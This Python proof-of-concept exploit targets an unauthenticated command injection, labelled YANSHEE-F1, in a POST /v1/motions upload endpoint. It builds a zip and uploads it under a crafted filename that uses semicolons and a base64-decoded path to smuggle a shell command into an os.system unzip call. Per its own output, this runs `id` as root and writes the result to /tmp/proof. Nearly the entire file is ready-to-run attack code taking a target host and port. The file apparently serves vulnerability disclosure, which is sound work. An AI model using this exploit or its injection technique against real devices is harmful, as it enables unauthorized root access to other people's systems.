#!/usr/bin/env python3
"""YANSHEE-F1: unauthenticated OS command injection in POST /v1/motions.

Builds a valid motion archive and uploads it with a filename that breaks out of
the os.system('unzip -o -d <dir> <name>') call.  The injected command writes
`id` to /tmp/proof; the endpoint still answers 200 {"code":0}.

Usage: python3 poc.py [host] [port]
"""
import io
import sys
import zipfile
import http.client

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9090

# base64("/tmp/proof") -> the payload cannot contain a literal '/' because the
# upload is first written with file.save('/tmp/' + filename).
FILENAME = 'p;id>$(echo L3RtcC9wcm9vZg==|base64 -d);.zip'


def build_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("poc.hts", b"POC")
    return buf.getvalue()


def main():
    data = build_zip()
    boundary = "----yansheef1"
    body = b"\r\n".join([
        ("--" + boundary).encode(),
        ('Content-Disposition: form-data; name="file"; filename="%s"' % FILENAME).encode(),
        b"Content-Type: application/zip",
        b"",
        data,
        ("--" + boundary + "--").encode(),
        b"",
    ])
    conn = http.client.HTTPConnection(HOST, PORT, timeout=120)
    conn.request("POST", "/v1/motions", body=body, headers={
        "Content-Type": "multipart/form-data; boundary=" + boundary,
        "Content-Length": str(len(body)),
    })
    resp = conn.getresponse()
    print("[*] filename : %s" % FILENAME)
    print("[*] status   : %d" % resp.status)
    print("[*] response : %s" % resp.read().decode("utf-8", "replace").strip())
    conn.close()
    print("[*] the command `id` has been executed as root and written to /tmp/proof")


if __name__ == "__main__":
    main()
